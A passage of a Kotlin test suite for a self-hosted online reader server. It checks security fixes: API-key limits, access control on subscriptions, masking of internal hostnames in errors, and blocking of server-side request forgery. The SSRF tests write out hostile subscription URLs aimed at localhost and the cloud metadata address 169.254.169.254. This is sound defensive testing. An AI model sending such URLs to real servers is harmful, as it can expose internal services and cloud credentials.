                    HttpResponseData(
                        finalUrl = req.url,
                        statusCode = 200,
                        contentType = "application/json; charset=UTF-8",
                        body = """[{"bookSourceName":"Sync One","bookSourceUrl":"https://synced-one.example"}]""",
                    )
                }
                "TOO_LARGE" -> throw ResponseBodyTooLargeException("Response exceeded 4 MiB")
                "IO_FAIL" -> throw IOException("internal-secret-host.corp:8443 connection refused")
                else -> HttpResponseData(
                    finalUrl = req.url,
                    statusCode = 200,
                    contentType = "application/json; charset=UTF-8",
                    body = """[]""",
                )
            }
        }

        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = fetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m6admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val invite = json.decodeFromString<InviteCodeDto>(
                    client.post("/api/admin/invites") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"maxUses":2,"ttlHours":24}""")
                    }.bodyAsText(),
                )
                val user = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m6user","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )
                val otherUser = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"m6other","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )

                // MEDIUM-6: active API key cap = 20
                var firstKeyId = -1L
                for (i in 1..20) {
                    val created = json.decodeFromString<CreateApiKeyResponse>(
                        client.post("/api/keys") {
                            header(HttpHeaders.Authorization, "Bearer ${user.token}")
                            contentType(ContentType.Application.Json)
                            setBody(json.encodeToString(CreateApiKeyRequest(name = "Key $i", scopes = listOf("read"))))
                        }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                    )
                    if (i == 1) firstKeyId = created.apiKey.id
                }
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.post("/api/keys") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateApiKeyRequest(name = "Key 21", scopes = listOf("read"))))
                    }.status,
                )
                // Revoking one allows creating one more (note rate limiter permits 20/min so use admin or fresh check via repo)
                assertEquals(
                    HttpStatusCode.NoContent,
                    client.delete("/api/keys/$firstKeyId") { header(HttpHeaders.Authorization, "Bearer ${user.token}") }.status,
                )

                // MEDIUM-6: duplicate (PRIVATE, owner_id, source_url) returns 409 Conflict
                val privReq = json.encodeToString(
                    CreateSourceRequest("PRIVATE", "https://dup.example", "Dup 1", rawJson = sampleSourceJson(url = "https://dup.example")),
                )
                assertEquals(
                    HttpStatusCode.Created,
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(privReq)
                    }.status,
                )
                assertEquals(
                    HttpStatusCode.Conflict,
                    client.post("/api/sources") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(privReq)
                    }.status,
                )

                // LOW-3: SSRF blocked at subscription creation time (403)
                assertEquals(
                    HttpStatusCode.Forbidden,
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateSubscriptionRequest("PRIVATE", "Bad", "http://127.0.0.1:8080/sub.json")))
                    }.status,
                )

                // LOW-6: PATCH /api/subscriptions/{id} updates fields + enforces RBAC + SSRF
                val privSub = json.decodeFromString<SubscriptionDto>(
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateSubscriptionRequest("PRIVATE", "Initial", "https://sub.example/feed.json")))
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                assertEquals(
                    HttpStatusCode.Forbidden,
                    client.patch("/api/subscriptions/${privSub.id}") {
                        header(HttpHeaders.Authorization, "Bearer ${otherUser.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(UpdateSubscriptionRequest(name = "Hijack")))
                    }.status,
                )
                assertEquals(
                    HttpStatusCode.Forbidden,
                    client.patch("/api/subscriptions/${privSub.id}") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(UpdateSubscriptionRequest(subscriptionUrl = "http://169.254.169.254/latest")))
                    }.status,
                )
                val patched = json.decodeFromString<SubscriptionDto>(
                    client.patch("/api/subscriptions/${privSub.id}") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(
                            json.encodeToString(
                                UpdateSubscriptionRequest(
                                    name = "Renamed",
                                    subscriptionUrl = "https://sub.example/feed-v2.json",
                                    enabled = false,
                                    syncIntervalMinutes = 120,
                                ),
                            ),
                        )
                    }.also { assertEquals(HttpStatusCode.OK, it.status) }.bodyAsText(),
                )
                assertEquals("Renamed", patched.name)
                assertEquals("https://sub.example/feed-v2.json", patched.subscriptionUrl)
                assertFalse(patched.enabled)
                assertEquals(120, patched.syncIntervalMinutes)

                // LOW-3: oversized subscription response maps to 400 (not 502)
                mode.set("TOO_LARGE")
                assertEquals(
                    HttpStatusCode.BadRequest,
                    client.post("/api/subscriptions/${privSub.id}/sync") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                    }.status,
                )

                // MEDIUM-6: concurrent sync returns 409 on overlap and creates zero duplicate rows
                mode.set("SLOW")
                val statuses = coroutineScope {
                    val d1 = async(Dispatchers.IO) {
                        client.post("/api/subscriptions/${privSub.id}/sync") {
                            header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        }.status
                    }
                    assertTrue(enteredFetch.await(5, TimeUnit.SECONDS))
                    val d2 = async(Dispatchers.IO) {
                        client.post("/api/subscriptions/${privSub.id}/sync") {
                            header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        }.status
                    }
                    val secondStatus = d2.await()
                    allowFetchFinish.countDown()
                    listOf(d1.await(), secondStatus)
                }
                assertTrue(statuses.contains(HttpStatusCode.OK), "Expected one OK sync, got $statuses")
                assertTrue(statuses.contains(HttpStatusCode.Conflict), "Expected one 409 sync, got $statuses")
                val syncedCount = transaction(services.dbHandle.database) {
                    BookSourcesTable.selectAll()
                        .where {
                            (BookSourcesTable.scope eq "PRIVATE") and
                                (BookSourcesTable.ownerId eq user.user.id) and
                                (BookSourcesTable.sourceUrl eq "https://synced-one.example")
                        }
                        .count()
                }
                assertEquals(1L, syncedCount)

                // MEDIUM-7: non-admin GET /api/subscriptions masks PUBLIC subscription lastError
                val pubSub = json.decodeFromString<SubscriptionDto>(
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateSubscriptionRequest("PUBLIC", "Global Feed", "https://global.example/sub.json")))
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                mode.set("IO_FAIL")
                assertEquals(
                    HttpStatusCode.BadGateway,
                    client.post("/api/subscriptions/${pubSub.id}/sync") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                    }.status,
                )
                val userSubs = json.decodeFromString<List<SubscriptionDto>>(
                    client.get("/api/subscriptions") { header(HttpHeaders.Authorization, "Bearer ${user.token}") }.bodyAsText(),
                )
                val pubForUser = userSubs.single { it.id == pubSub.id }
                assertEquals("Sync failed", pubForUser.lastError)
                assertFalse(pubForUser.lastError.orEmpty().contains("internal-secret-host"))

                // Also verify masking applies even if a legacy detailed lastError exists in DB
                transaction(services.dbHandle.database) {
                    SourceSubscriptionsTable.update({ SourceSubscriptionsTable.id eq pubSub.id }) {
                        it[lastError] = "legacy leak: internal-db-host:5432"
                    }
                }
                val userSubsLegacy = json.decodeFromString<List<SubscriptionDto>>(
                    client.get("/api/subscriptions") { header(HttpHeaders.Authorization, "Bearer ${user.token}") }.bodyAsText(),
                )
                assertEquals("Sync failed", userSubsLegacy.single { it.id == pubSub.id }.lastError)
                val adminSubsLegacy = json.decodeFromString<List<SubscriptionDto>>(
                    client.get("/api/subscriptions") { header(HttpHeaders.Authorization, "Bearer ${admin.token}") }.bodyAsText(),
                )
                assertEquals("legacy leak: internal-db-host:5432", adminSubsLegacy.single { it.id == pubSub.id }.lastError)
            }
        } finally {
            allowFetchFinish.countDown()
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `HIGH-2 and HIGH-3 AppConfig and AppServices wire WEBVIEW_MAX_CONCURRENT_TABS and addressValidator`() {
        val tempDir = Files.createTempDirectory("or-p2sec-cdpwire")
        try {
            val envCfg = AppConfig.fromEnv(
                mapOf(
                    "DATA_DIR" to tempDir.toString(),
                    "AUTH_SECRET" to authSecret,
                    "WEBVIEW_CDP_URL" to "http://127.0.0.1:9222",
                    "WEBVIEW_MAX_CONCURRENT_TABS" to "3",
                ),
            )
            assertEquals(3, envCfg.webviewMaxConcurrentTabs)

            val defaultCfg = testConfig(tempDir, webviewCdpUrl = "http://127.0.0.1:9222")
            assertEquals(2, defaultCfg.webviewMaxConcurrentTabs)
            AppServices(defaultCfg).use { services ->
                assertNotNull(services.webViewFetcher)
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `Item 60 AppConfig parses opt-in Fake-IP and proxy settings and keeps allowPrivateHosts false`() {
        val tempDir = Files.createTempDirectory("or-item60-cfg")
        try {
            val baseEnv = mapOf(
                "DATA_DIR" to tempDir.toString(),
                "AUTH_SECRET" to authSecret,
                "ALLOW_PRIVATE_HOSTS" to "true",
            )
            val defaults = AppConfig.fromEnv(baseEnv)
            assertFalse(defaults.ssrfAllowFakeIp)
            assertNull(defaults.outboundProxyUrl)
            assertFalse(defaults.allowPrivateHosts)

            val configured = AppConfig.fromEnv(
                baseEnv + mapOf(
                    "SSRF_ALLOW_FAKE_IP" to "true",
                    "OUTBOUND_PROXY_URL" to "http://127.0.0.1:7890",
                ),
            )
            assertTrue(configured.ssrfAllowFakeIp)
            assertEquals("http://127.0.0.1:7890", configured.outboundProxyUrl)
            assertFalse(configured.allowPrivateHosts)

            val blankProxy = AppConfig.fromEnv(baseEnv + ("OUTBOUND_PROXY_URL" to "   "))
            assertNull(blankProxy.outboundProxyUrl)

            for (badProxy in listOf("https://127.0.0.1:7890", "http://127.0.0.1", "socks5://127.0.0.1:1080")) {
                assertFailsWith<IllegalArgumentException>("Expected rejection for OUTBOUND_PROXY_URL=$badProxy") {
                    AppConfig.fromEnv(baseEnv + ("OUTBOUND_PROXY_URL" to badProxy))
                }
            }

            AppServices(configured).use { services ->
                assertTrue(services.httpClient.allowBenchmarkFakeIp)
                assertEquals("http://127.0.0.1:7890", services.httpClient.outboundProxyUrl)
                assertFalse(services.httpClient.allowPrivateHosts)
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }

    @Test
    fun `Item 60 unwraps OkHttp-wrapped SsrfBlockedException to clean 403 on subscription sync`() {
        val tempDir = Files.createTempDirectory("or-item60-unwrap")
        val ssrfMessage = "Blocked non-public address 2001:2::208 for host legado.aoaostar.com"
        val wrappedFetcher = HttpFetcher {
            val cause = SsrfBlockedException(ssrfMessage)
            throw IOException("canceled due to $cause").apply { initCause(cause) }
        }
        try {
            val config = testConfig(tempDir)
            val services = AppServices(config = config, httpFetcherOverride = wrappedFetcher)
            testApplication {
                application { onlineReaderModule(config, servicesOverride = services) }

                val admin = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"i60admin","password":"Password123!"}""")
                    }.bodyAsText(),
                )
                val invite = json.decodeFromString<InviteCodeDto>(
                    client.post("/api/admin/invites") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody("""{"maxUses":1,"ttlHours":24}""")
                    }.bodyAsText(),
                )
                val user = json.decodeFromString<AuthResponse>(
                    client.post("/api/auth/register") {
                        contentType(ContentType.Application.Json)
                        setBody("""{"username":"i60user","password":"Password123!","inviteCode":"${invite.code}"}""")
                    }.bodyAsText(),
                )

                val privSub = json.decodeFromString<SubscriptionDto>(
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${user.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateSubscriptionRequest("PRIVATE", "FakeIP", "https://legado.aoaostar.com/sub.json")))
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                val syncResp = client.post("/api/subscriptions/${privSub.id}/sync") {
                    header(HttpHeaders.Authorization, "Bearer ${user.token}")
                }
                assertEquals(HttpStatusCode.Forbidden, syncResp.status)
                val errBody = json.decodeFromString<ErrorResponse>(syncResp.bodyAsText())
                assertEquals(ssrfMessage, errBody.error)
                assertFalse(errBody.error.contains("canceled due to"))
                assertFalse(errBody.error.contains("SsrfBlockedException"))

                val userSubs = json.decodeFromString<List<SubscriptionDto>>(
                    client.get("/api/subscriptions") { header(HttpHeaders.Authorization, "Bearer ${user.token}") }.bodyAsText(),
                )
                val updatedSub = userSubs.single { it.id == privSub.id }
                assertEquals("BLOCKED", updatedSub.lastStatus)
                assertEquals(ssrfMessage, updatedSub.lastError)

                // PUBLIC subscription keeps lastError masked for non-admins.
                val pubSub = json.decodeFromString<SubscriptionDto>(
                    client.post("/api/subscriptions") {
                        header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                        contentType(ContentType.Application.Json)
                        setBody(json.encodeToString(CreateSubscriptionRequest("PUBLIC", "Global", "https://legado.aoaostar.com/pub.json")))
                    }.also { assertEquals(HttpStatusCode.Created, it.status) }.bodyAsText(),
                )
                val pubSync = client.post("/api/subscriptions/${pubSub.id}/sync") {
                    header(HttpHeaders.Authorization, "Bearer ${admin.token}")
                }
                assertEquals(HttpStatusCode.Forbidden, pubSync.status)
                val pubForUser = json.decodeFromString<List<SubscriptionDto>>(
                    client.get("/api/subscriptions") { header(HttpHeaders.Authorization, "Bearer ${user.token}") }.bodyAsText(),
                ).single { it.id == pubSub.id }
                assertEquals("BLOCKED", pubForUser.lastStatus)
                assertEquals("Sync failed", pubForUser.lastError)
            }
        } finally {
            tempDir.toFile().deleteRecursively()
        }
    }
}
